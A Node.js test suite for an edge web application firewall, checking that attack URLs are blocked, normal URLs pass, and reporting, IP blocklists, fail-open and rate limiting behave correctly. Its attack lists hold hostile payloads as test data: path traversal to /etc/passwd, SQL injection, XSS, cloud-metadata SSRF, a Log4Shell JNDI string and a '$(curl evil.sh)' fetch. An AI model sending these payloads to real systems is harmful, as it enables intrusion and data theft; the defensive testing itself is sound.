"use strict";
// The edge WAF (worker/edge.js): detection accuracy (attacks must be refused, normal URLs must pass) and behaviour
// (reporting is throttled, IP blocks are enforced only with the worker key, log/off modes, fail-open).
//   node tests/waf.js                 tests worker/edge.js
//   IBK_DIR=dist node tests/waf.js    tests the built dist/_worker.js
const fs = require('fs');
const os = require('os');
const path = require('path');
const http = require('http');
const { pathToFileURL } = require('url');

const ROOT = path.resolve(__dirname, '..');
const DIR = path.resolve(ROOT, process.env.IBK_DIR || 'public');
const SRC = fs.existsSync(path.join(DIR, '_worker.js')) ? path.join(DIR, '_worker.js') : path.join(ROOT, 'worker', 'edge.js');
let fails = 0; const check = (n, c, extra) => { console.log((c ? 'PASS' : 'FAIL') + '  ' + n + (c || extra === undefined ? '' : '   → ' + extra)); if (!c) fails++; };

const KEY = 'worker-shared-key-0123456789';
const SB = { down: false, reports: [], blocklistCalls: 0, blocked: ['203.0.113.9'] };
const sbServer = http.createServer((req, res) => {
  let body = ''; req.on('data', (d) => { body += d; }); req.on('end', () => {
    if (SB.down) { res.writeHead(503); return res.end('down'); }
    const b = body ? JSON.parse(body) : {};
    const json = (x) => { res.writeHead(200, { 'content-type': 'application/json' }); res.end(JSON.stringify(x)); };
    if (req.url === '/rest/v1/rpc/sec_report') { SB.reports.push(b); return json(true); }
    if (req.url === '/rest/v1/rpc/sec_blocklist') { SB.blocklistCalls++; return json(b.p_key === KEY ? SB.blocked : []); }
    if (req.url.startsWith('/rest/v1/platform_settings')) return json([{ value: '' }]);
    res.writeHead(404); res.end('[]');
  });
});
const ASSETS = { async fetch() { return new Response('<!doctype html><title>platform</title>', { headers: { 'content-type': 'text/html; charset=utf-8', 'x-from': 'assets' } }); } };
const tick = (ms = 30) => new Promise((r) => setTimeout(r, ms));

(async () => {
  await new Promise((r) => sbServer.listen(0, '127.0.0.1', r));
  const SB_URL = 'http://127.0.0.1:' + sbServer.address().port;
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'ibk-waf-'));
  let n = 0;
  const load = async () => { const f = path.join(dir, 'edge' + (++n) + '.mjs'); fs.copyFileSync(SRC, f); return (await import(pathToFileURL(f).href)).default; };   // fresh module state each time
  const mk = (env) => ({ SB_URL, ASSETS, APP_HOSTS: 'ibtkar.ly,localhost', EDGE_SITES: 'off', ...env });
  const ctx = { waitUntil: () => {} };
  const get = (edge, p, env, ip, method = 'GET') => edge.fetch(new Request('https://ibtkar.ly' + p, { method, headers: ip ? { 'cf-connecting-ip': ip } : {} }), mk(env), ctx);

  // ---------- 1) detection accuracy ----------
  const edge0 = await load();
  const insp = (p, m) => { const u = new URL('https://x.test' + p); return edge0.__test.wafInspect(u.pathname, u.search, m || 'GET'); };
  const attacks = {
    traversal: ['/../../etc/passwd', '/%2e%2e/%2e%2e/etc/passwd', '/%252e%252e/%252e%252e/secret', '/..%2f..%2fsecret', '/x%00.png', '/..%5c..%5csecret', '/?f=../../../etc/hosts'],
    probe: ['/.env', '/.git/config', '/wp-login.php', '/wp-admin/', '/phpmyadmin/', '/xmlrpc.php', '/a/b.php', '/backup.sql', '/cgi-bin/test.cgi', '/actuator/env', '/.htaccess', '/id_rsa', '/x.aspx'],
    sqli: ['/?id=1 union select null,null', '/?id=1+UNION/**/ALL+SELECT+1', "/?u=1%27%20or%20%271%27=%271", '/?q=1;drop table users', '/?q=pg_sleep(5)', '/?id=1 or 1=1', '/?q=1 and 2=2', '/?q=select+password+from+auth.users', '/?x=waitfor delay \'0:0:5\''],
    xss: ['/?q=<script>alert(1)</script>', '/?q=%3Cscript%3Ealert(1)%3C/script%3E', '/?x="><img src=x onerror=alert(1)>', '/?u=javascript:alert(1)', '/?q=<svg/onload=alert(1)>', '/?q=%253Cscript%253E', '/?a=<iframe src=x>', '/?c=document.cookie'],
    ssrf: ['/?url=http://169.254.169.254/latest/meta-data/', '/?next=http://localhost:8080/admin', '/?file=file:///etc/passwd', '/?u=http://127.0.0.1/', '/?link=//192.168.1.1/x', '/?x=http://metadata.google.internal/'],
    cmd: ['/?c=;cat /etc/passwd', '/?x=${jndi:ldap://evil/a}', '/?cmd=|whoami', '/?q=`id`', '/?f=/proc/self/environ', '/?a=$(curl evil.sh)'],
  };
  for (const [cls, list] of Object.entries(attacks)) {
    const miss = list.filter((p) => !insp(p));
    check(`blocks ${cls}: ${list.length - miss.length}/${list.length}`, miss.length === 0, 'missed: ' + miss.join('  '));
  }
  check('blocks an oversized URL (414)', (insp('/' + 'a'.repeat(3000)) || {}).status === 414);
  check('refuses TRACE (405)', (insp('/', 'TRACE') || {}).status === 405);
  const normal = ['/', '/index.html', '/royal', '/royal/', '/ai-cafe', '/assets/core.1a2b3c4d.js', '/vendor/supabase.min.js', '/manifest.json', '/robots.txt', '/sitemap.xml', '/.well-known/security.txt',
    '/?utm_source=facebook&utm_medium=cpc&utm_campaign=eid', '/royal?ref=whatsapp&fbclid=IwAR0abcDEF_123', '/?q=select+a+plan+from+the+list', '/search?q=union+of+cafes', '/c/abc123', '/s/royal?lang=ar', '/?next=/admin',
    '/?redirect=https://example.com/page', '/?name=%D8%B1%D9%88%D9%8A%D8%A7%D9%84', '/%D8%B1%D9%88%D9%8A%D8%A7%D9%84', '/ai-cafe?table=5&note=1%3D1', '/?lang=ar&id=5&page=2', '/?q=black+or+white',
    '/?q=rock+and+roll', '/?sort=price&order=desc', '/?email=a%40b.com', '/?msg=hello%20world!', '/royal?booking=1&date=2026-12-05&service=cut', '/?a=1&b=2&c=3&utm_content=a%2Fb', '/?s=node.js', '/?q=it%27s+great', '/?ids=1,2,3', '/?x=sh', '/?x=id'];
  const fp = normal.filter((p) => insp(p));
  check(`passes ${normal.length - fp.length}/${normal.length} normal URLs (no false positives)`, fp.length === 0, 'blocked: ' + fp.map((p) => p + ' [' + insp(p).rule + ']').join('  '));

  // ---------- 2) behaviour through the real handler ----------
  let edge = await load(); SB.reports = [];
  let r = await get(edge, '/.env', { SEC_REPORT_KEY: KEY }, '198.51.100.7');
  let txt = await r.text(); await tick();
  check('attack → 403 with a reference id, no rule name leaked', r.status === 403 && /ref [0-9a-f]{6,8}/.test(txt) && !/probe|traversal|sqli|xss/.test(txt));
  check('block page is not cacheable and has a locked-down CSP', r.headers.get('cache-control') === 'no-store' && /default-src 'none'/.test(r.headers.get('content-security-policy')));
  check('reported once with kind, IP and the worker key', SB.reports.length === 1 && SB.reports[0].p_kind === 'waf.probe' && SB.reports[0].p_ip === '198.51.100.7' && SB.reports[0].p_key === KEY, JSON.stringify(SB.reports));
  await get(edge, '/.env', { SEC_REPORT_KEY: KEY }, '198.51.100.7'); await get(edge, '/.env', { SEC_REPORT_KEY: KEY }, '198.51.100.7'); await tick();
  check('same IP + same rule is reported once per minute (no log flooding)', SB.reports.length === 1, SB.reports.length);
  await get(edge, '/?q=<script>', { SEC_REPORT_KEY: KEY }, '198.51.100.7'); await tick();
  check('a different rule from the same IP is reported', SB.reports.length === 2 && SB.reports[1].p_kind === 'waf.block');
  r = await get(edge, '/royal?utm_source=x', {}, '198.51.100.8');
  check('normal request passes through to the platform', r.status === 200 && r.headers.get('x-from') === 'assets');
  r = await edge.fetch({ url: 'https://ibtkar.ly/', method: 'TRACE', headers: new Headers() }, mk({}), ctx);
  check('TRACE → 405 with Allow', r.status === 405 && /GET/.test(r.headers.get('allow') || '')); await tick();

  edge = await load(); SB.reports = [];
  for (let i = 0; i < 60; i++) await get(edge, '/wp-login.php?x=' + i, {}, '192.0.2.' + (i + 1));
  await tick(60);
  check('report budget: 60 attackers in a minute → at most 30 reports', SB.reports.length === 30, SB.reports.length);

  edge = await load(); SB.reports = [];
  r = await get(edge, '/.env', { WAF: 'log' }, '198.51.100.9'); await tick();
  check('WAF=log: the attack is reported but NOT blocked', r.status === 200 && SB.reports.length === 1);
  edge = await load(); SB.reports = [];
  r = await get(edge, '/.env', { WAF: 'off' }, '198.51.100.9'); await tick();
  check('WAF=off: no blocking, no reporting', r.status === 200 && SB.reports.length === 0);

  // ---------- 3) IP blocklist ----------
  edge = await load(); SB.blocklistCalls = 0;
  r = await get(edge, '/', { SEC_REPORT_KEY: KEY }, '203.0.113.9');
  check('a blocked IP gets 403 on the very first request (list fetched with the key)', r.status === 403 && SB.blocklistCalls === 1);
  r = await get(edge, '/', { SEC_REPORT_KEY: KEY }, '203.0.113.10');
  check('another IP is served', r.status === 200);
  await get(edge, '/', { SEC_REPORT_KEY: KEY }, '203.0.113.10'); await get(edge, '/', { SEC_REPORT_KEY: KEY }, '203.0.113.11');
  check('the list is cached (1 fetch for several visitors)', SB.blocklistCalls === 1, SB.blocklistCalls);
  edge = await load(); SB.blocklistCalls = 0;
  r = await get(edge, '/', {}, '203.0.113.9');
  check('without the worker key nothing is fetched or enforced (list is not public)', r.status === 200 && SB.blocklistCalls === 0);
  edge = await load();
  r = await get(edge, '/', { SEC_REPORT_KEY: 'wrong-key-wrong-key-wrong' }, '203.0.113.9');
  check('with a wrong key the database returns an empty list → not enforced', r.status === 200);
  edge = await load(); SB.down = true;
  r = await get(edge, '/', { SEC_REPORT_KEY: KEY }, '203.0.113.9'); const r2 = await get(edge, '/royal', { SEC_REPORT_KEY: KEY }, '198.51.100.1'); SB.down = false;
  check('database down → fail-open: the platform is still served (and attacks still blocked by rules)', r.status === 200 && r2.status === 200 && (await get(edge, '/.env', { SEC_REPORT_KEY: KEY }, '198.51.100.1')).status === 403);

  // ---------- 4) per-IP rate limit ----------
  edge = await load(); SB.reports = [];
  let last, codes = {};
  for (let i = 0; i < 260; i++) { last = await get(edge, '/', {}, '198.51.100.50'); codes[last.status] = (codes[last.status] || 0) + 1; }
  check('rate limit: 240 pass, the rest are 429 with Retry-After', codes[200] === 240 && codes[429] === 20 && last.headers.get('retry-after') === '30', JSON.stringify(codes));
  r = await get(edge, '/', {}, '198.51.100.51');
  check('rate limit is per IP: another visitor is unaffected', r.status === 200);
  await tick(); check('the rate-limit event is reported (waf.rate)', SB.reports.some((x) => x.p_kind === 'waf.rate'));
  r = await get(edge, '/'); check('requests without a client IP are not rate-limited or blocked', r.status === 200);

  sbServer.close();
  console.log(fails ? `\n${fails} FAILED` : '\nall passed');
  process.exit(fails ? 2 : 0);
})().catch((e) => { console.error('Error', e); process.exit(3); });
